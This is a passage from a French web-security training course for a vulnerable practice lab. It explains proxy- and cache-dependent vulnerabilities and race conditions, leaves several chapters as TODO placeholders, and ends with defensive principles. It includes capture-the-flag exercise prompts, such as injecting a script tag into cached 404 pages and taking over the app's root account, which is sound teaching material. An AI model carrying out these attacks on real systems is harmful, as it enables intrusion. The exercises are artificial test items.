Parfois, certaines applications sont vulnérables mais pas exploitables dans l'environnement de développement. Pourtant, dans l'environnement de production, elles sont bien vulnérables et exploitables. La différence entre le développement et la production vient de l'architecture. En production, on ajoute généralement différents composants pour sécuriser ou optimiser l'application, comme des WAF, des IPS/IDS, des systèmes de filtrage ou des reverse proxys. Ces composants peuvent interpréter, modifier ou mettre en cache les requêtes et les réponses, ce qui peut avoir des impacts inattendus sur la sécurité de l'application.

Vous pouvez exploiter une vulnérabilité dans le cache des pages 404 via la méthode GET, et une autre sur les pages 404 via la méthode POST. Pour obtenir le flag infectez les pages avec une balise script.

## 9.4 Est-ce possible sans cache ?

L'exercice 7 n'a pas cette "*mauvaise configuration*", pourtant une vulnérabilité devient exploitable sous le proxy qui tourne sur le port `tcp/8000`. L'exploitation est possible à cause de la présence du proxy, sans aucune mauvaise configuration, simplement parce que le serveur n'implémente pas certaines fonctionnalités.

> En résumé: le serveur seul contient une vulnérabilité non exploitable, avec le proxy devant le serveur la vulnérabilité devient exploitable alors qu'il n'y a aucune mauvaise configuration.

## 9.5 Race condition

Une Race Condition (ou condition de concurrence) est une vulnérabilité qui apparaît lorsque plusieurs opérations s'exécutent simultanément ou de manière concurrente.

Dans une application Web, plusieurs traitements de requêtes peuvent effectuer des opérations simultanément sur les mêmes données. Si le serveur ne gère pas correctement ces accès concurrents, il peut produire un résultat inattendu.

Une Race Condition peut notamment entraîner :

 - Le contournement de règles métier.
 - La modification incohérente de données.
 - L'utilisation multiple d'une ressource normalement utilisable une seule fois.
 - Le contournement de certaines vérifications de sécurité.

Une Race Condition apparaît fréquemment lorsqu'une opération est composée de plusieurs étapes qui ne sont pas protégées contre les accès concurrents.

## 9.6 Prototype pollution

**TODO**

## 9.7 CWE-502: Insecure Deserialization

**TODO**

## 9.8 Supply chain attack

**TODO**

## 9.9 Mauvaises configurations

**TODO** -> Apache directory listing (.htaccess) -> faire un exercice.

## 9.10 Chaîne d'approvisionnement, algorithmes, outils et plugins

Tout ce que vous utilisez dans une application web ou pour faire fonctionner l'application web peut être vulnérable: frameworks, librairies, serveur web, système d'exploitation, algorithmes de hachage et de chiffrement, langage de programmation et même les moyens de déploiement peuvent rendre l'application vulnérable.

Dans certains cas, les composants ne sont pas vulnérables, mais leur utilisation rend l'application vulnérable.

> Une élévation de privilèges est possible sur le dashboard, prenez le contrôle du compte `root` de l'application web.

Surface d’attaque non exhaustive d’une application web (représentation simplifiée et minimale):

![Architecture Web](WebArchitecture.svg)

---

# 10. Méthodologie des tests d'intrusion

**TODO**

---

# 11. Pratiquez !

Voici une application web vulnérable, serez capable de trouver les vulnérabilités et de les exploiter ?

---

# 12. Conclusion

La sécurité d'une application Web repose sur plusieurs principes fondamentaux:

* Ne jamais faire confiance aux entrées utilisateur.
* Séparer les données des instructions.
* Protéger les informations sensibles.
* Appliquer une authentification et des permissions robustes, en appliquant toujours un contrôle d'accès sur toutes les ressources, par défaut au plus restrictif.
* Maintenir les composants à jour.
* Concevoir la sécurité dès la conception, la sécurité et les approches du déploiement sont à prendre en compte.
* Auditer le code dans le même contexte qu'en production.
* Vérifier le code, par des revues humaines mais aussi par des outils d'analyse statique, dynamique, au runtime et automatiser la surveillance des vulnérabilités sur les composants prérequis. L'IA peut analyser du code pour les vulnérabilités.

# License

Licensed under the [GPL, version 3](https://www.gnu.org/licenses/).
